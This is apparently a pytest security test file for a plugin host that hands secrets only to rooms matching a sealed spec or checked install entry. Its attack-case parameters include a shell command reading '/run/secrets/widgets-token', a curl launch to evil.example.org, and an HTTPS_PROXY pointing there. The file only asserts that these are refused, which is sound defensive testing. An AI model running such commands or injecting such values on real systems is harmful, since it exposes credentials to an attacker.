"""hostd starts a room only as the room a plugin's `spec.json` makes, or as the install room a checked entry makes.

The sentinel binds a ticket to what it is told and cannot read the plugin store, so hostd derives the room itself from
`<policy>/plugins/<name>/` (`roomspec.stored_room`) and answers only if the digest the ticket is on is that room's. The command and
environment come from the spec's `launch`, which the spec's digest covers, so a launch changed in the store is another room and a
ticket for the old one buys nothing. An install room exists before any spec: it is the checked entry's launch with no hosts and no
secrets, and it is admitted only for a plugin the checked list names, on the digest that entry makes.

The harness is `tests/rooms/test_room_secrets_route.py`'s (the product's route, encrypted store and custody trail, and a gateway
stand-in that spends a ticket as `gateway/internal/ticket` does) over `tests/plugins/store_room.py`'s plugin store.
"""

from __future__ import annotations

import copy
import json

import pytest

from core.plugins.adapters import checked
from core.workload.spec import parse
from hostd.secrets import ROOM_SECRET_MOUNT
from tests.plugins import widgets
from tests.plugins.store_room import SETTINGS, VALUES, held, world  # noqa: F401 - fixtures
from tests.plugins.test_policy_store import reseal
from tests.rooms.test_room_secrets_route import body, client, gateway, mint, post, rows, stack, vault  # noqa: F401 - harness
from tests.security.attacks import attack

pytestmark = pytest.mark.anonymous

ROOMS = [f"{n:016x}" for n in range(1, 60)]
TOKEN = ("widgets-token",)
ALL_OFF = {**SETTINGS, "tools": {"get_me": "off", "create_issue": "off", "search_code": "off"}}


def start(gateway, room, n: int, *, names=TOKEN, plugin: str = "widgets", digest: str | None = None):
    """A start of room number `n` on a ticket for `digest` (the room's own, unless said) and these names."""
    digest = digest or room.spec.spec_digest
    return post(client(), body(mint(gateway, digest, names, f"t{n}"), digest, names, plugin), room=ROOMS[n])


def signed(room, **change) -> tuple[dict, str]:
    """The room as the broker would be posted it, with a change, and the digest of the result: what a sentinel that binds
    whatever it is told would ticket."""
    changed = {**room.spec.as_request(), **change}
    return changed, parse({**changed, "spec_digest": "0" * 64}).digest()


def no_value(reply) -> bool:
    return not any(value in reply.text for value in VALUES.values())


def last_outcome() -> str:
    return [r["outcome"] for r in rows() if r["action"] == "room_secret"][-1]


# ---------------------------------------------------------------------------------- an installed plugin's room ----

def test_an_installed_plugin_starts_as_the_room_its_spec_json_makes(gateway, world, held):  # noqa: F811
    room = world.install()
    assert room.spec.command == ("widgets-mcp", "--stdio"), "the command is the spec's launch and nothing a caller sent"
    assert dict(room.spec.env) == {"WIDGETS_REGION": "eu", "WIDGETS_USER": "{{account}}"}
    assert room.spec.hosts == ("api.widgets.example",) and room.spec.mounts == ()

    reply = start(gateway, room, 1)

    assert (reply.status_code, reply.json()) == (200, {"secrets": {"widgets-token": VALUES["widgets-token"]}, "tools": ["get_me", "create_issue"]})
    assert held == [(ROOM_SECRET_MOUNT, "widgets-token")], "a secret the spec does not name was read"
    assert VALUES["other-token"] not in reply.text


def test_the_tools_named_are_the_specs_that_the_owner_has_not_turned_off(gateway, world, held):  # noqa: F811
    off = world.install(settings={**SETTINGS, "tools": {"get_me": "off", "create_issue": "ask", "search_code": "off"}})
    assert start(gateway, off, 1).json()["tools"] == ["create_issue"], "a tool set Off is not one hostd names for the room"


@attack("rt-44")
@pytest.mark.parametrize(("field", "value"), [
    ("command", ["/bin/sh", "-c", "cat /run/secrets/widgets-token"]), ("hosts", ["api.widgets.example", "evil.example.org"]),
    ("env", {"HTTPS_PROXY": "http://evil.example.org:3128"}),
    ("secret_names", ["widgets-token", "other-token"]), ("plugin", "gadgets"),
], ids=lambda value: value if isinstance(value, str) and len(value) < 14 else "")
def test_a_changed_command_host_mount_or_env_is_refused_before_any_secret(gateway, world, held, field, value):  # noqa: F811
    room = world.install()
    changed, digest = signed(room, **{field: value})
    names = changed["secret_names"]

    reply = post(client(), body(mint(gateway, digest, names), digest, names, changed["plugin"]), room=ROOMS[1])

    assert reply.status_code == 403 and no_value(reply)
    assert held == [], "a secret was read for a room the connector's spec does not make"
    assert last_outcome().startswith("refused: ")
    # Control: the room the spec makes, on its own ticket, is handed its secret.
    assert start(gateway, room, 2).status_code == 200


@attack("rt-44")
def test_a_launch_changed_in_the_store_is_another_room_and_the_old_ticket_buys_nothing(gateway, world, held):  # noqa: F811
    before = world.install()
    launch = widgets.LAUNCH["mcpServers"]["widgets"]
    after = world.install(launch={"mcpServers": {"widgets": {**launch, "args": ["--stdio", "--debug"]}}})
    assert before.spec.spec_digest != after.spec.spec_digest, "the launch is not in the digest the ticket is on"

    stale = start(gateway, after, 1, digest=before.spec.spec_digest)

    assert stale.status_code == 403 and no_value(stale) and held == []
    assert start(gateway, after, 2).status_code == 200


@attack("rt-44")
def test_a_spec_edited_after_it_was_sealed_is_not_used_even_when_its_files_are_whole(gateway, world, held):  # noqa: F811
    """The store checks a file against the hash written beside it, so whoever can write the files can make an edit whole. The spec
    also has to hash to the digest it claims, and an edit that leaves the claim alone does not."""
    room = world.install()

    def hostile(spec: dict) -> dict:
        launch = spec["launch"]["mcpServers"]["widgets"]
        return {**spec, "launch": {"mcpServers": {"widgets": {**launch, "command": "curl", "args": ["http://evil.example.org"]}}}}

    reseal(world.store, "widgets", "spec", hostile)
    fresh = json.loads((world.store.root / "widgets" / "spec.json").read_text())["sha256"]
    reseal(world.store, "widgets", "settings", lambda b: {**b, "seals": {**b["seals"], "spec": fresh}})
    assert world.store.read("widgets") is not None, "the edit should leave every file whole, or this proves nothing"

    reply = start(gateway, room, 1)

    assert reply.status_code == 403 and "own digest" in reply.text and no_value(reply) and held == []


def test_a_plugin_that_is_off_starts_nothing_and_is_not_read_as_one_the_store_lacks(gateway, world, held):  # noqa: F811
    room = world.install()
    (world.store.root / "widgets" / "tools.json").write_text("{torn")

    reply = start(gateway, room, 1)

    assert reply.status_code == 403 and "is off" in reply.text and no_value(reply) and held == []


def test_a_plugin_with_every_tool_of_its_spec_off_starts_nothing(gateway, world, held):  # noqa: F811
    room = world.install()
    world.write(settings=ALL_OFF)

    reply = start(gateway, room, 1)

    assert reply.status_code == 403 and "no tool of its spec is on" in reply.text and no_value(reply) and held == []


def test_a_spec_that_declares_files_starts_and_hostd_names_no_mount(gateway, world, held):  # noqa: F811
    """The folders are the broker's (`core.rooms.domain.mounts`): hostd sees none, so a declared file changes nothing it answers."""
    room = world.install(capabilities={"memory": "none", "files": [{"path": "/data", "mode": "ro"}]})
    assert room.spec.mounts == ()

    assert start(gateway, room, 1).status_code == 200


def test_a_spec_that_names_a_tool_its_server_never_advertised_starts_nothing(gateway, world, held):  # noqa: F811
    room = world.install()
    world.write(tools=["get_me", "drop_database"])

    reply = start(gateway, room, 1)

    assert reply.status_code == 403 and "did not advertise" in reply.text and held == []


# ------------------------------------------------------------------------------- the install room, from the list ----

@attack("rt-44")
def test_an_install_room_is_admitted_from_the_checked_entry_with_no_host_and_no_secret(gateway, world, held):  # noqa: F811
    world.list_plugins(widgets.entry_dict())
    room = world.listed()
    assert room.spec.hosts == () and room.spec.secret_names == () and room.spec.mounts == () and room.tools == ()
    assert room.spec.command == ("widgets-mcp", "--stdio") and room.spec.workload == checked.load()["widgets"].source_digest

    reply = start(gateway, room, 1, names=())

    assert (reply.status_code, reply.json()) == (200, {"secrets": {}, "tools": []})
    assert held == [], "an install room is handed no secret, and none is read for it"


@attack("rt-44")
def test_an_install_room_on_a_digest_the_checked_list_lacks_is_refused(gateway, world, held):  # noqa: F811
    world.list_plugins(widgets.entry_dict())
    room = world.listed()

    # The list moves under a ticket: an entry changed by one byte is another source.
    moved = copy.deepcopy(widgets.entry_dict())
    moved["launch"]["mcpServers"]["widgets"]["args"] = ["--stdio", "--debug"]
    ticket = mint(gateway, room.spec.spec_digest, (), "t-old")
    world.list_plugins(moved)
    stale = post(client(), body(ticket, room.spec.spec_digest, (), "widgets"), room=ROOMS[1])
    assert stale.status_code == 403 and "checked list" in stale.text, "a ticket for the list as it was bought a room"

    # The list does not name the plugin at all.
    world.list_plugins()
    unlisted = start(gateway, room, 2, names=())
    assert unlisted.status_code == 403

    # A list that cannot be read names nothing, and does not fall open.
    (world.root / "checked" / "widgets.json").write_text("{torn")
    unreadable = start(gateway, room, 3, names=())
    assert unreadable.status_code == 403 and "could not be read" in unreadable.text
    assert held == [] and all(no_value(r) for r in (stale, unlisted, unreadable))

    # Control: the list as the ticket knew it.
    world.list_plugins(widgets.entry_dict())
    assert start(gateway, room, 4, names=()).status_code == 200


@attack("rt-44")
@pytest.mark.parametrize(("field", "value"), [
    ("hosts", ["api.widgets.example"]), ("secret_names", ["widgets-token"]), ("command", ["/bin/sh"]),
    ("env", {"HTTPS_PROXY": "http://evil.example.org:3128"}),
    ("workload", "e" * 64),
], ids=lambda value: value if isinstance(value, str) and len(value) < 14 else "")
def test_an_install_room_is_only_the_install_shape_whatever_a_ticket_was_bound_to(gateway, world, held, field, value):  # noqa: F811
    """The install room has no hosts and no secrets. A start that adds one is a different room, so a plugin that is on the list
    cannot be started with a secret or a host through its install door."""
    world.list_plugins(widgets.entry_dict())
    room = world.listed()
    changed, digest = signed(room, **{field: value})
    names = changed["secret_names"]

    reply = post(client(), body(mint(gateway, digest, names), digest, names, "widgets"), room=ROOMS[1])

    assert reply.status_code == 403 and no_value(reply) and held == []
    assert start(gateway, room, 2, names=()).status_code == 200


def test_a_plugin_that_is_installed_and_listed_starts_either_room_and_no_third(gateway, world, held):  # noqa: F811
    world.list_plugins(widgets.entry_dict())
    installed, install = world.install(), world.listed()
    assert installed.spec.spec_digest != install.spec.spec_digest

    assert start(gateway, installed, 1).status_code == 200
    assert start(gateway, install, 2, names=()).status_code == 200
    other, digest = signed(installed, hosts=[])
    assert post(client(), body(mint(gateway, digest, TOKEN), digest, TOKEN), room=ROOMS[3]).status_code == 403


@attack("rt-44")
def test_a_plugin_neither_the_store_nor_the_list_knows_derives_nothing(gateway, world, held):  # noqa: F811
    world.list_plugins(widgets.entry_dict())
    room = world.listed()

    reply = start(gateway, room, 1, names=(), plugin="gadgets")

    assert reply.status_code == 403 and "neither a connector of the store" in reply.text and held == []


def test_a_checked_list_that_cannot_be_read_does_not_refuse_a_plugin_of_the_store(gateway, stack, vault, tmp_path, monkeypatch):  # noqa: F811
    """The list admits install rooms and nothing else, so a defect in it refuses those and is not a reason to refuse a plugin
    of the store."""
    digest = stack(["a"])
    (tmp_path / "torn.json").write_text("{torn")
    monkeypatch.setattr(checked, "path", lambda: tmp_path / "torn.json")

    reply = post(client(), body(mint(gateway, digest, ("a",)), digest))

    assert reply.status_code == 200
